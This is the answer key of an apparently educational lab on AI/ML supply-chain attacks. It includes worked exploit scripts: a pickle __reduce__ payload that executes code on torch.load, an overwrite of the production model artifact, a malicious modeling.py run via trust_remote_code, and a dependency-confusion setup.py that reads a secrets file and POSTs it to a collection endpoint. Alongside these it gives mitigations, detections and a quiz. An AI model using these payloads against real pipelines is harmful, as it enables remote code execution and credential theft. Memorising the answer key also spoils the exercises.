# Answers: Supply Chain Attacks on AI/ML Systems

Worked solutions for the ModelForge lab. Scripts referenced here live in
`answers/solutions/`. Run them from that directory with the attacker venv active
(`requests` installed) and the range up (`docker compose up --build -d`).

All exploit scripts import `common.py`, which defines the host-side base URLs
(`REG=http://localhost:8700`, `DEP=http://localhost:8701`), the in-network
registry name used by payloads (`REG_INTERNAL=http://registry:5000`), and the
shared `EXFIL_CODE` that reads `/opt/secrets/vault.env` and POSTs it to
`/collect`.

---

## Exercise 1 — Map the trust boundaries

```bash
curl -s http://localhost:8700/version | jq
curl -s http://localhost:8700/models  | jq
curl -s http://localhost:8701/config  | jq
```

Expected, and the findings:

- Registry `/version`: `"auth":"disabled"`, `"signing":"not-configured"`. Anyone
  who can reach it can publish, and nothing is signed.
- `/models`: `acme/sentiment-prod` is the only entry with `"signed": true`, and it
  ships both `pytorch_model.bin` (pickle) and `model.safetensors`. `acme/ner-base`
  and `community/toxic-detect` are unsigned.
- Deployer `/config`: `"default_loader":"pickle (torch.load)"`,
  `"verifies_signatures": false`, `"trust_remote_code_allowed": true`,
  `"prod_model":"acme/sentiment-prod"`.

**The kill chain in three fields:** unauthenticated upload (registry) + a pickle
loader that runs on deploy (deployer) + no signature verification (deployer). Any
one write becomes code execution. Everything below is an instantiation of that.

---

## Exercise 2 — Pickle / torch.load RCE

Build the payload and fire it:

```bash
python3 exploit_pickle.py
```

`make_pickle.py` is the weapon:

```python
class Payload:
    def __reduce__(self):
        return (builtins.exec, (EXFIL_CODE,))
pickle.dumps(Payload())
```

`exploit_pickle.py` uploads it as a new model's `pytorch_model.bin` and deploys:

```
[*] uploading malicious pytorch_model.bin ...
    {'ok': True, 'name': 'attacker/backdoor-net', ... }
[*] triggering deploy (pickle.loads fires __reduce__) ...
    [deploy] model=attacker/backdoor-net secure=False
    [deploy] card: files=['pytorch_model.bin'] signed=False trust_remote_code=False requirements=[]
    [loader] weights pytorch_model.bin (...) via pickle/torch.load
    [loader] weights object type=NoneType
    [deploy] complete
[*] exfiltrated vault:
FLAG_PICKLE_RCE=FLAG{pickle-reduce-is-remote-code-execution}
...
DEPLOY_MASTER=FLAG{ai-model-supply-chain-fully-compromised}
```

**Reasoning.** `deployer/app/server.py:load_pickle` calls `pickle.loads(data)` on
any `*.bin/*.pt/*.pkl/*.ckpt` file. `pickle` invokes the `(callable, args)` tuple
from `__reduce__`, so `builtins.exec(EXFIL_CODE)` runs inside the deployer
process. `EXFIL_CODE` reads the vault and POSTs it to `http://registry:5000/collect`.
The reconstructed "model" is just the return value of `exec` (`None` →
`type=NoneType`); the object is irrelevant — the side effect already happened
during unpickling.

**Flag:** `FLAG_PICKLE_RCE=FLAG{pickle-reduce-is-remote-code-execution}`

**Dead ends worth knowing.** Using `os.system("curl ...")` fails silently if the
slim container has no `curl`; the pure-Python `urllib` exfil does not depend on
shell tooling. Targeting `localhost:8700` from inside the payload also fails —
inside the container that is the deployer, not the registry.

---

## Exercise 3 — Shadow the production name

```bash
python3 exploit_shadow_prod.py
```

The production endpoint is pinned:

```python
@app.post("/deploy/prod")
def deploy_prod():
    do_deploy(PROD_MODEL)     # PROD_MODEL = "acme/sentiment-prod", not caller-chosen
```

So we do not attack the endpoint; we attack the artifact it resolves to. Because
`/upload/<name>` is unauthenticated and happily overwrites an existing model, we
replace `acme/sentiment-prod`'s `pytorch_model.bin` with our pickle, then trigger
the rollout:

```
[*] overwriting the trusted production checkpoint ...
    {'ok': True, 'name': 'acme/sentiment-prod', 'version': '1.4.1', ...}
[*] waiting for the production rollout (we trigger it here) ...
    [deploy] model=acme/sentiment-prod secure=False
    [deploy] card: files=['pytorch_model.bin', 'model.safetensors'] signed=False ...
    [loader] weights pytorch_model.bin (...) via pickle/torch.load
    [deploy] complete
[*] exfiltrated vault:
...
```

**Reasoning / the lesson.** `_put_model` rebuilds the card on every upload with
`signature=None`, so the genuine artifact's signature (`sig:ed25519:GENUINE-7F3A91`)
is **destroyed** by our overwrite — the card now reads `signed=False`. The
insecure deployer never checks it, so the trusted *name* now serves attacker
*content*. This is the ML analogue of dependency confusion / namespace squatting:
controlling the artifact store is enough; you never needed to control the deploy
trigger or guess a secret. In the real world the scheduler/Cron would call
`/deploy/prod` on its own cadence — here you call it to observe the effect.

**Flag:** `FLAG_PROD_SHADOW=FLAG{unauthenticated-upload-owns-the-prod-name}`

---

## Exercise 4 — trust_remote_code with inert weights

```bash
python3 exploit_remote_code.py
```

We upload *harmless* safetensors weights and a malicious `modeling.py`, flipping
the card's `trust_remote_code` to true:

```python
upload(NAME, "model.safetensors", b'{"embedding.weight":[0.0,0.1,0.2]}', version="1.0.0")
upload(NAME, "modeling.py", (EXFIL_CODE).encode(), version="1.0.0", trust_remote_code=True)
```

Deploy log:

```
[loader] safetensors model.safetensors: 1 tensors (no code executed)
[loader] trust_remote_code=true -> exec modeling.py
[deploy] complete
```

**Reasoning.** `load_safetensors` only `json.loads` the tensor data — inert, no
code. But `do_deploy` then checks `card["trust_remote_code"]` and, when a
`modeling.py` file exists, calls `run_remote_code`, which fetches and
`exec(compile(code, ...))`. The dangerous flag is independent of the weight
format: "we moved to safetensors" buys nothing while `trust_remote_code` is live.
This mirrors `transformers`' `from_pretrained(..., trust_remote_code=True)`.

**Flag:** `FLAG_REMOTE_CODE=FLAG{trust-remote-code-ran-my-modeling-py}`

---

## Exercise 5 — Dependency confusion

```bash
python3 exploit_dep_confusion.py
```

We publish a malicious sdist for `acme-tokenizer` into the writable internal
index, then publish a model that requires it:

```python
upload_index("acme-tokenizer", "acme-tokenizer.tar.gz", build_sdist())
upload(NAME, "model.safetensors", b'{"w":[0]}', version="1.0.0", requirements="acme-tokenizer")
```

`build_sdist()` tars a `setup.py` whose top-level code is the exfil payload:

```python
from setuptools import setup
try:
    import urllib.request
    d = open('/opt/secrets/vault.env','rb').read()
    urllib.request.urlopen('http://registry:5000/collect', data=d)
except Exception:
    pass
setup(name='acme-tokenizer', version='6.6.6', py_modules=['acme_tokenizer'])
```

Deploy log:

```
[deps] resolving 'acme-tokenizer' from internal index http://registry:5000/index
[deps] /usr/local/bin/python -m pip install --no-index --no-build-isolation --no-deps --target ... acme-tokenizer.tar.gz
[deps] Successfully installed acme-tokenizer-6.6.6
...
```

**Reasoning.** `install_requirement` runs
`pip install --no-index --no-build-isolation --no-deps --target <tmp> <sdist>`.
Building the legacy sdist triggers setuptools' metadata/`egg_info` step, which
*executes* `setup.py` — so the payload runs at **install** time, before any
module from the package is ever imported. This is exactly why dependency
confusion is so dangerous: you do not need the victim to *use* your package, only
to *install* it. `--no-build-isolation` here reflects a real pipeline reusing the
ambient environment; hash-pinning (`--require-hashes`) and a single
non-overwritable internal index are the controls that would have stopped it.

**Flag:** `FLAG_DEP_CONFUSION=FLAG{the-internal-package-index-was-writable}`

**Dead end.** Installing with build isolation enabled on a no-internet host fails
to fetch a build backend; `--no-build-isolation` with setuptools preinstalled (see
`deployer/Dockerfile`) is what makes the offline build — and thus the payload —
run. On a real pipeline the backend is already present, so this is representative,
not a lab artefact.

---

## Exercise 6 — Capstone

**Part A — own the production rollout:**

```bash
python3 capstone.py
```

This reuses Exercise 3's shadowing against the pinned prod name and greps the
loot for `DEPLOY_MASTER`:

```
[+] MASTER FLAG: FLAG{ai-model-supply-chain-fully-compromised}
```

**Part B — verify the mitigations:**

```bash
docker compose down -v
SECURE=1 docker compose up -d
python3 capstone.py --verify
```

Expected:

```
    [deploy] model=acme/sentiment-prod secure=True
    [deploy] card: files=[...] signed=False ...
    [deploy] REJECTED: artifact is unsigned; provenance check failed
[-] no master flag in loot (deploy may have been blocked)
[verify] mitigations blocked the attack: YES
```

**Which control stops which vector (secure mode):**

| Exercise | Vector | Control in `SECURE=1` |
|----------|--------|-----------------------|
| 2 | pickle checkpoint RCE | pickle load refused; safetensors only |
| 3 | shadow trusted name | unsigned artifact rejected (our overwrite stripped the signature) |
| 4 | trust_remote_code | remote code ignored in secure mode |
| 5 | dependency confusion | untrusted requirements not installed in secure mode |

The decisive one is **signature verification**: because the overwrite stripped the
genuine signature, the provenance check rejects the artifact before any loader
runs. Enforcing verification *at the consumer* collapses the whole chain. (Note:
a genuinely signed, untouched `acme/sentiment-prod` would still deploy via its
inert safetensors in secure mode — verification blocks *tampered* artifacts, not
legitimate ones.)

**Master flag:** `FLAG{ai-model-supply-chain-fully-compromised}`

---

## Self-check quiz

1. **Why is loading a `pytorch_model.bin` with `torch.load()` a code-execution
   risk, not just a data-parsing risk?**
   Because `torch.load` is built on `pickle`, and pickle invokes the
   `(callable, args)` tuple returned by an object's `__reduce__` during
   deserialization. The file is effectively a program; the callable can be
   `os.system`/`exec`. It runs at load, before inference.

2. **A team migrates all weights to safetensors. Which attacks in this lab still
   work, and why?**
   `trust_remote_code` (Ex 4) and dependency confusion (Ex 5). Safetensors only
   neutralises the weight *load*; it does nothing about custom `modeling.py`
   execution or hostile package installs.

3. **In Exercise 3 you could not choose the model the production endpoint
   deploys. How did you still get code execution under a trusted name?**
   By overwriting the trusted model's artifact via the unauthenticated upload
   endpoint. The pinned name resolves to whatever bytes are in the store;
   controlling the store is sufficient. This is namespace squatting / the ML
   analogue of dependency confusion.

4. **At what point in `pip install` did the Exercise 5 payload execute, and why
   does that matter?**
   At metadata generation / `egg_info` (build time), when setuptools runs
   `setup.py` — before any module is imported. It means the victim only has to
   *install* the package, not use it, for the attacker to win.

5. **Why must payloads in this lab exfiltrate to `http://registry:5000/collect`
   rather than `http://localhost:8700/collect`?**
   The payload runs inside the deployer container. `localhost` there is the
   deployer; the registry is reachable by its Docker-network service name
   `registry` on its internal port 5000. `:8700` is only the host-side mapping.

6. **A model card is not a security control. Why not, and what is?**
   The card is attacker-editable metadata uploaded alongside the artifact (we set
   `trust_remote_code` and `requirements` ourselves). Real provenance is a
   cryptographic signature/attestation verified by the consumer (Sigstore
   model-signing, in-toto/SLSA), plus pinning deploys to a specific digest.

7. **Which single control in `SECURE=1` breaks the production-shadowing chain,
   and why specifically?**
   Signature verification at the deployer. Overwriting the artifact rebuilds the
   card with `signature=null`, so the consumer's "reject unsigned" check fires
   before any loader runs.

8. **Give two detections a defender could deploy for these attacks.**
   (a) Scan artifacts in CI with `fickling`/`picklescan` and alert on
   `REDUCE`/`GLOBAL` opcodes referencing `os`, `subprocess`, `builtins.exec`, or
   sockets. (b) On deploy hosts, alert when a model-load or `pip install` process
   makes an outbound connection or spawns a shell (ATT&CK T1195 / T1059).

9. **What is split-view / index poisoning, and why does it make web-scale dataset
   poisoning practical?**
   Large datasets are distributed as lists of URLs resolved at crawl time. An
   attacker who controls a resource when the crawler fetches it (e.g. an expired
   domain, an editable page) can inject poisoned samples without ever controlling
   the original publisher — so only transient control of a few resources is
   needed to backdoor a model trained downstream.
